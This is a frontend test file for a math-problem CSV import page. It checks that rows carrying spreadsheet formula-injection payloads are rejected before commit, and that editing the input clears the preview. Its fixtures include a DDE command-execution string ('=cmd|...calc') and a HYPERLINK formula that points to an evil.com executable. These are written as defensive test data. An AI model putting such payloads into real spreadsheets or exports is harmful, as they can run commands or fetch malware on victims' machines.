// @vitest-environment jsdom
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import * as jestDomMatchers from '@testing-library/jest-dom/matchers';
import { render, screen, fireEvent, waitFor, cleanup } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import ImportPage from '../v2/pages/ImportPage.jsx';
import api from '../utils/api.js';

expect.extend(jestDomMatchers);
afterEach(cleanup);

const mockNavigate = vi.fn();
vi.mock('react-router-dom', async () => {
  const actual = await vi.importActual('react-router-dom');
  return {
    ...actual,
    useNavigate: () => mockNavigate,
  };
});

vi.mock('../utils/api.js', () => ({
  default: {
    post: vi.fn(),
  },
  getApiErrorMessage: (err, fallback = 'Something went wrong.') => {
    const data = err?.response?.data;
    if (data && typeof data === 'object' && data.error) {
      if (typeof data.error === 'string') return data.error;
      if (typeof data.error.message === 'string') return data.error.message;
      if (typeof data.error.code === 'string') return data.error.code;
    }
    if (data && typeof data === 'object' && typeof data.message === 'string') return data.message;
    return fallback;
  },
}));

describe('Challenger Empirical Stress Suite: ImportPage & Formula Injection Defenses', () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  describe('Adversarial Formula Injection Exclusion at Commit', () => {
    it('empirically verifies exclusion of all formula injection variants (=, +, -, @, \\t, \\r)', async () => {
      const maliciousRows = [
        {
          index: 2,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: "=cmd|' /C calc'!A0", topics: ['Algebra'], difficulty: '5' },
        },
        {
          index: 3,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: '@HYPERLINK("http://evil.com/x.exe")', topics: ['Algebra'], difficulty: '5' },
        },
        {
          index: 4,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: '+1234567890', topics: ['Math'], difficulty: '5' },
        },
        {
          index: 5,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: '-9876543210', topics: ['Math'], difficulty: '5' },
        },
        {
          index: 6,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: '\t=cmd', topics: ['Math'], difficulty: '5' },
        },
        {
          index: 7,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: '\r=cmd', topics: ['Math'], difficulty: '5' },
        },
        {
          index: 8,
          valid: false,
          errors: ['"answer" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: 'Valid math problem', answer: '=evil()', topics: ['Algebra'], difficulty: '5' },
        },
        {
          index: 9,
          valid: true,
          errors: [],
          payload: { latex: 'Compute $\\int_0^1 x^2 dx$', topics: ['Calculus'], difficulty: '3' },
        },
      ];

      api.post.mockResolvedValueOnce({
        data: {
          validCount: 1,
          errorCount: 7,
          rows: maliciousRows,
        },
      });

      render(
        <MemoryRouter>
          <ImportPage />
        </MemoryRouter>
      );

      const textarea = screen.getByRole('textbox', { name: /import/i });
      fireEvent.change(textarea, { target: { value: 'content,topics\n...' } });
      fireEvent.click(screen.getByRole('button', { name: /Parse/i }));

      // Preview displays 8 problems found (1 valid)
      expect(await screen.findByText(/8 problems found \(1 valid\)/i)).toBeInTheDocument();

      // Commit button says Import (1)
      const commitBtn = screen.getByRole('button', { name: /Import \(1\)/i });
      expect(commitBtn).not.toBeDisabled();

      api.post.mockResolvedValueOnce({
        data: { created: 1, skipped: 7 },
      });

      fireEvent.click(commitBtn);

      await waitFor(() => {
        expect(api.post).toHaveBeenCalledWith('/import/commit', expect.any(Object));
      });

      const commitCall = api.post.mock.calls.find((call) => call[0] === '/import/commit');
      const submittedRows = commitCall[1].rows;

      // STRICT EMPIRICAL CHECKS:
      // 1. Exactly 1 row submitted
      expect(submittedRows.length).toBe(1);
      // 2. The submitted row must be the clean valid row
      expect(submittedRows[0].payload.latex).toBe('Compute $\\int_0^1 x^2 dx$');
      expect(submittedRows[0].valid).toBe(true);
      // 3. ZERO formula injection rows made it into the payload
      for (const row of submittedRows) {
        expect(row.valid).toBe(true);
        const l = row.payload?.latex || '';
        expect(l.startsWith('=')).toBe(false);
        expect(l.startsWith('+')).toBe(false);
        expect(l.startsWith('-')).toBe(false);
        expect(l.startsWith('@')).toBe(false);
        expect(l.startsWith('\t')).toBe(false);
        expect(l.startsWith('\r')).toBe(false);
        expect(row.payload?.answer?.startsWith('=')).toBeFalsy();
      }
    });

    it('blocks commit when 100% of rows are invalid formula injections', async () => {
      const allMaliciousRows = [
        {
          index: 2,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: "=cmd|' /C calc'!A0", topics: ['Algebra'] },
        },
        {
          index: 3,
          valid: false,
          errors: ['"content" starts with a formula character (= + - @) and was rejected.'],
          payload: { latex: '@HYPERLINK("http://evil.com")', topics: ['Algebra'] },
        },
      ];

      api.post.mockResolvedValueOnce({
        data: {
          validCount: 0,
          errorCount: 2,
          rows: allMaliciousRows,
        },
      });

      render(
        <MemoryRouter>
          <ImportPage />
        </MemoryRouter>
      );

      const textarea = screen.getByRole('textbox', { name: /import/i });
      fireEvent.change(textarea, { target: { value: 'content,topics\n...' } });
      fireEvent.click(screen.getByRole('button', { name: /Parse/i }));

      expect(await screen.findByText(/2 problems found \(0 valid\)/i)).toBeInTheDocument();

      // Import button should be disabled because validCount === 0
      const importBtn = screen.getByRole('button', { name: /Import \(0\)/i });
      expect(importBtn).toBeDisabled();

      // Clicking disabled button does not call commit
      fireEvent.click(importBtn);
      expect(api.post).toHaveBeenCalledTimes(1); // Only preview call
    });
  });

  describe('Textarea Edit Invalidation Stress', () => {
    it('empirically invalidates preview result and unmounts Import button on any single character edit', async () => {
      api.post.mockResolvedValueOnce({
        data: {
          validCount: 2,
          errorCount: 0,
          rows: [
            { index: 2, valid: true, errors: [], payload: { latex: 'Problem A', topics: ['Math'] } },
            { index: 3, valid: true, errors: [], payload: { latex: 'Problem B', topics: ['Math'] } },
          ],
        },
      });

      render(
        <MemoryRouter>
          <ImportPage />
        </MemoryRouter>
      );

      const textarea = screen.getByRole('textbox', { name: /import/i });
      fireEvent.change(textarea, { target: { value: 'content,topics\nProblem A,Math\nProblem B,Math' } });
      fireEvent.click(screen.getByRole('button', { name: /Parse/i }));

      // Preview displays
      expect(await screen.findByRole('button', { name: /Import \(2\)/i })).toBeInTheDocument();
      expect(screen.getByText('Problem A')).toBeInTheDocument();
      expect(screen.getByText('Problem B')).toBeInTheDocument();
      expect(screen.getByText(/2 problems found \(2 valid\)/i)).toBeInTheDocument();

      // User types a single letter into textarea
      fireEvent.change(textarea, { target: { value: 'content,topics\nProblem A,Math\nProblem B,Math!' } });

      // Immediate invalidation verification:
      // 1. Import button must be gone
      expect(screen.queryByRole('button', { name: /Import/i })).toBeNull();
      // 2. Results list must be unmounted
      expect(screen.queryByText('Problem A')).toBeNull();
      expect(screen.queryByText('Problem B')).toBeNull();
      expect(screen.queryByText(/problems found/i)).toBeNull();

      // Attempting to invoke commit is impossible as button is absent
      const allButtons = screen.getAllByRole('button');
      const commitButtons = allButtons.filter((b) => b.textContent.includes('Import'));
      expect(commitButtons.length).toBe(0);
    });

    it('clears preview when user clears the textarea completely', async () => {
      api.post.mockResolvedValueOnce({
        data: {
          validCount: 1,
          errorCount: 0,
          rows: [{ index: 2, valid: true, errors: [], payload: { latex: 'P1', topics: ['M'] } }],
        },
      });

      render(
        <MemoryRouter>
          <ImportPage />
        </MemoryRouter>
      );

      const textarea = screen.getByRole('textbox', { name: /import/i });
      fireEvent.change(textarea, { target: { value: 'valid csv' } });
      fireEvent.click(screen.getByRole('button', { name: /Parse/i }));

      expect(await screen.findByRole('button', { name: /Import \(1\)/i })).toBeInTheDocument();

      // Clear textarea
      fireEvent.change(textarea, { target: { value: '' } });

      expect(screen.queryByRole('button', { name: /Import/i })).toBeNull();
      expect(screen.queryByText('P1')).toBeNull();
    });
  });

  describe('Row Validity Flag Resolution', () => {
    it('handles nested payload.valid when top-level valid is undefined', async () => {
      // Backend returns rows where valid is only on payload
      const rowsWithNestedValid = [
        {
          index: 2,
          payload: { latex: 'Nested Valid', topics: ['Math'], valid: true },
        },
        {
          index: 3,
          payload: { latex: 'Nested Invalid', topics: ['Math'], valid: false },
        },
      ];

      api.post.mockResolvedValueOnce({
        data: {
          validCount: 1,
          errorCount: 1,
          rows: rowsWithNestedValid,
        },
      });

      render(
        <MemoryRouter>
          <ImportPage />
        </MemoryRouter>
      );

      const textarea = screen.getByRole('textbox', { name: /import/i });
      fireEvent.change(textarea, { target: { value: 'csv' } });
      fireEvent.click(screen.getByRole('button', { name: /Parse/i }));

      expect(await screen.findByRole('button', { name: /Import \(1\)/i })).toBeInTheDocument();

      api.post.mockResolvedValueOnce({
        data: { created: 1, skipped: 1 },
      });

      fireEvent.click(screen.getByRole('button', { name: /Import \(1\)/i }));

      await waitFor(() => {
        expect(api.post).toHaveBeenCalledWith('/import/commit', expect.any(Object));
      });

      const commitCall = api.post.mock.calls.find((call) => call[0] === '/import/commit');
      const submittedRows = commitCall[1].rows;
      expect(submittedRows.length).toBe(1);
      expect(submittedRows[0].payload.latex).toBe('Nested Valid');
    });
  });
});
